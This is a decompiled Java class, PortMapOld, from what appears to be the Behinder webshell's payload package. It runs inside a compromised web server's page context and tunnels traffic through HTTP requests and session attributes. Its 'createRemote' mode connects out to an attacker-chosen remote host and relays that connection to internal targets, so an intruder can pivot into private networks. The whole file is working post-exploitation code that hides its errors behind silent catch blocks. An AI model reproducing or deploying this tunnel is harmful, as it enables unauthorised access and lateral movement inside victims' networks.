/*
 * Decompiled with CFR 0.153-SNAPSHOT (d6f6758-dirty).
 */
package net.rebeyond.behinder.payload.java;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.lang.reflect.Method;
import java.net.InetSocketAddress;
import java.nio.ByteBuffer;
import java.nio.channels.SocketChannel;
import java.util.Arrays;
import java.util.Enumeration;
import java.util.Map;
import java.util.Random;

public class PortMapOld
implements Runnable {
    public static String action;
    public static String targetIP;
    public static String targetPort;
    public static String socketHash;
    public static String remoteIP;
    public static String remotePort;
    public static String extraData;
    private Object Request;
    private Object Response;
    private Object Session;
    String localKey;
    String remoteKey;
    String type;
    Object httpSession;

    public boolean equals(Object obj) {
        try {
            this.fillContext(obj);
            this.portMap();
        } catch (Exception exception) {
            // empty catch block
        }
        return true;
    }

    private void createTunnel() throws Exception {
        String localSessionKey = "local_" + targetIP + "_" + targetPort + "_" + socketHash;
        String target = targetIP;
        int port = Integer.parseInt(targetPort);
        SocketChannel socketChannel = SocketChannel.open();
        socketChannel.connect(new InetSocketAddress(target, port));
        socketChannel.configureBlocking(false);
        this.sessionSetAttribute(this.Session, localSessionKey, socketChannel);
        this.Response.getClass().getMethod("setStatus", Integer.TYPE).invoke(this.Response, 200);
    }

    public void portMap() throws Exception {
        block18: {
            block23: {
                block22: {
                    block21: {
                        String localSessionKey;
                        block20: {
                            block19: {
                                localSessionKey = "local_" + targetIP + "_" + targetPort + "_" + socketHash;
                                if (!action.equals("createLocal")) break block19;
                                try {
                                    String target = targetIP;
                                    int port = Integer.parseInt(targetPort);
                                    SocketChannel socketChannel = SocketChannel.open();
                                    socketChannel.connect(new InetSocketAddress(target, port));
                                    socketChannel.configureBlocking(false);
                                    this.sessionSetAttribute(this.Session, localSessionKey, socketChannel);
                                    this.Response.getClass().getMethod("setStatus", Integer.TYPE).invoke(this.Response, 200);
                                } catch (Exception e) {
                                    try {
                                        Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                                        Method write = so.getClass().getMethod("write", byte[].class);
                                        write.invoke(so, new Object[]{new byte[]{55, 33, 73, 54}});
                                        write.invoke(so, new Object[]{e.getMessage().getBytes()});
                                        so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                                        so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                                        break block18;
                                    } catch (Exception ex) {
                                        ex.printStackTrace();
                                    }
                                }
                                break block18;
                            }
                            if (!action.equals("read")) break block20;
                            SocketChannel socketChannel = (SocketChannel)this.sessionGetAttribute(this.Session, localSessionKey);
                            if (socketChannel == null) {
                                return;
                            }
                            try {
                                socketChannel.configureBlocking(false);
                                ByteArrayOutputStream bos = new ByteArrayOutputStream();
                                ByteBuffer buf = ByteBuffer.allocate(512);
                                int length = socketChannel.read(buf);
                                while (length > 0) {
                                    byte[] data = Arrays.copyOfRange(buf.array(), 0, length);
                                    buf.clear();
                                    bos.write(data);
                                    length = socketChannel.read(buf);
                                }
                                if (length == -1) {
                                    socketChannel.close();
                                    this.createTunnel();
                                }
                                Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                                Method write = so.getClass().getMethod("write", byte[].class);
                                write.invoke(so, new Object[]{bos.toByteArray()});
                                so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                                so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                            } catch (Exception e) {
                                e.printStackTrace();
                                this.Response.getClass().getMethod("setStatus", Integer.TYPE).invoke(this.Response, 200);
                                try {
                                    Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                                    Method write = so.getClass().getMethod("write", byte[].class);
                                    write.invoke(so, new Object[]{new byte[]{55, 33, 73, 54}});
                                    write.invoke(so, new Object[]{e.getMessage().getBytes()});
                                    so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                                    so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                                    socketChannel.socket().close();
                                    break block18;
                                } catch (IOException ioException) {
                                    ioException.printStackTrace();
                                }
                            }
                            break block18;
                        }
                        if (!action.equals("write")) break block21;
                        SocketChannel socketChannel = (SocketChannel)this.sessionGetAttribute(this.Session, localSessionKey);
                        try {
                            byte[] extraDataByte = this.base64decode(extraData);
                            ByteBuffer buf = ByteBuffer.allocate(extraDataByte.length);
                            buf.clear();
                            buf.put(extraDataByte);
                            buf.flip();
                            while (buf.hasRemaining()) {
                                socketChannel.write(buf);
                            }
                        } catch (Exception e) {
                            try {
                                Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                                Method write = so.getClass().getMethod("write", byte[].class);
                                write.invoke(so, new Object[]{new byte[]{55, 33, 73, 54}});
                                write.invoke(so, new Object[]{e.getMessage().getBytes()});
                                so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                                so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                                socketChannel.socket().close();
                            } catch (IOException ioException) {
                                ioException.printStackTrace();
                            }
                        }
                        break block18;
                    }
                    if (!action.equals("closeLocal")) break block22;
                    Enumeration attributeNames = this.sessionGetAttributeNames(this.Session);
                    while (attributeNames.hasMoreElements()) {
                        String attrName = attributeNames.nextElement().toString();
                        if (!attrName.startsWith("local_")) continue;
                        this.sessionRemoveAttribute(this.Session, attrName);
                    }
                    break block18;
                }
                if (!action.equals("createRemote")) break block23;
                new Thread(new PortMapOld(this.localKey, this.remoteKey, "create", this.Session)).start();
                this.Response.getClass().getMethod("setStatus", Integer.TYPE).invoke(this.Response, 200);
                break block18;
            }
            if (!action.equals("closeRemote")) break block18;
            this.sessionSetAttribute(this.Session, "remoteRunning", false);
            Enumeration attributeNames = this.sessionGetAttributeNames(this.Session);
            while (attributeNames.hasMoreElements()) {
                String attrName = attributeNames.nextElement().toString();
                if (!attrName.startsWith("remote")) continue;
                this.sessionRemoveAttribute(this.Session, attrName);
            }
        }
    }

    public PortMapOld(String localKey, String remoteKey, String type, Object session) {
        this.localKey = localKey;
        this.remoteKey = remoteKey;
        this.httpSession = session;
        this.type = type;
    }

    public PortMapOld() {
    }

    @Override
    public void run() {
        block16: {
            block17: {
                block15: {
                    if (!this.type.equals("create")) break block15;
                    this.sessionSetAttribute(this.httpSession, "remoteRunning", true);
                    while (((Boolean)this.sessionGetAttribute(this.httpSession, "remoteRunning")).booleanValue()) {
                        try {
                            String target = targetIP;
                            int port = Integer.parseInt(targetPort);
                            String vps = remoteIP;
                            int vpsPort = Integer.parseInt(remotePort);
                            SocketChannel remoteSocketChannel = SocketChannel.open();
                            remoteSocketChannel.connect(new InetSocketAddress(vps, vpsPort));
                            String remoteKey = "remote_remote_" + remoteSocketChannel.socket().getLocalPort() + "_" + targetIP + "_" + targetPort;
                            this.sessionSetAttribute(this.httpSession, remoteKey, remoteSocketChannel);
                            int bytesRead = 0;
                            ByteBuffer buf = ByteBuffer.allocate(512);
                            bytesRead = remoteSocketChannel.read(buf);
                            if (bytesRead <= 0) continue;
                            remoteSocketChannel.configureBlocking(true);
                            SocketChannel localSocketChannel = SocketChannel.open();
                            localSocketChannel.connect(new InetSocketAddress(target, port));
                            localSocketChannel.configureBlocking(true);
                            String localKey = "remote_local_" + localSocketChannel.socket().getLocalPort() + "_" + targetIP + "_" + targetPort;
                            this.sessionSetAttribute(this.httpSession, localKey, localSocketChannel);
                            localSocketChannel.socket().getOutputStream().write(buf.array(), 0, bytesRead);
                            new Thread(new PortMapOld(localKey, remoteKey, "read", this.httpSession)).start();
                            new Thread(new PortMapOld(localKey, remoteKey, "write", this.httpSession)).start();
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                    }
                    break block16;
                }
                if (!this.type.equals("read")) break block17;
                while (((Boolean)this.sessionGetAttribute(this.httpSession, "remoteRunning")).booleanValue()) {
                    try {
                        SocketChannel localSocketChannel = (SocketChannel)this.sessionGetAttribute(this.httpSession, this.localKey);
                        SocketChannel remoteSocketChannel = (SocketChannel)this.sessionGetAttribute(this.httpSession, this.remoteKey);
                        ByteBuffer buf = ByteBuffer.allocate(512);
                        int bytesRead = localSocketChannel.read(buf);
                        OutputStream so = remoteSocketChannel.socket().getOutputStream();
                        while (bytesRead > 0) {
                            so.write(buf.array(), 0, bytesRead);
                            so.flush();
                            buf.clear();
                            bytesRead = localSocketChannel.read(buf);
                        }
                        so.flush();
                        so.close();
                    } catch (IOException e) {
                        try {
                            Thread.sleep(10L);
                        } catch (Exception remoteSocketChannel) {}
                    }
                }
                break block16;
            }
            if (!this.type.equals("write")) break block16;
            while (((Boolean)this.sessionGetAttribute(this.httpSession, "remoteRunning")).booleanValue()) {
                try {
                    SocketChannel localSocketChannel = (SocketChannel)this.sessionGetAttribute(this.httpSession, this.localKey);
                    SocketChannel remoteSocketChannel = (SocketChannel)this.sessionGetAttribute(this.httpSession, this.remoteKey);
                    ByteBuffer buf = ByteBuffer.allocate(512);
                    int bytesRead = remoteSocketChannel.read(buf);
                    OutputStream so = localSocketChannel.socket().getOutputStream();
                    while (bytesRead > 0) {
                        so.write(buf.array(), 0, bytesRead);
                        so.flush();
                        buf.clear();
                        bytesRead = remoteSocketChannel.read(buf);
                    }
                    so.flush();
                    so.close();
                } catch (IOException e) {
                    try {
                        Thread.sleep(10L);
                    } catch (Exception exception) {}
                }
            }
        }
    }

    private byte[] base64decode(String text) throws Exception {
        String version2 = System.getProperty("java.version");
        byte[] result = null;
        try {
            if (version2.compareTo("1.9") >= 0) {
                this.getClass();
                Class<?> Base642 = Class.forName("java.util.Base64");
                Object Decoder2 = Base642.getMethod("getDecoder", null).invoke(Base642, null);
                result = (byte[])Decoder2.getClass().getMethod("decode", String.class).invoke(Decoder2, text);
            } else {
                this.getClass();
                Class<?> Base643 = Class.forName("sun.misc.BASE64Decoder");
                Object Decoder3 = Base643.newInstance();
                result = (byte[])Decoder3.getClass().getMethod("decodeBuffer", String.class).invoke(Decoder3, text);
            }
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map objMap = (Map)obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    private Object sessionGetAttribute(Object session, String key) {
        Object result = null;
        try {
            result = session.getClass().getMethod("getAttribute", String.class).invoke(session, key);
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private void sessionSetAttribute(Object session, String key, Object value) {
        try {
            session.getClass().getMethod("setAttribute", String.class, Object.class).invoke(session, key, value);
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private Enumeration sessionGetAttributeNames(Object session) {
        Enumeration result = null;
        try {
            result = (Enumeration)session.getClass().getMethod("getAttributeNames", new Class[0]).invoke(session, new Object[0]);
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private void sessionRemoveAttribute(Object session, String key) {
        try {
            session.getClass().getMethod("removeAttribute", new Class[0]).invoke(session, key);
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private void doOutPut(Object response, byte[] data) throws Exception {
        Object so = response.getClass().getMethod("getOutputStream", new Class[0]).invoke(response, new Object[0]);
        Method write = so.getClass().getMethod("write", byte[].class);
        write.invoke(so, new Object[]{data});
        so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
        so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
    }

    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; ++i) {
            buf[i] = (byte)random.nextInt(256);
        }
        return buf;
    }
}

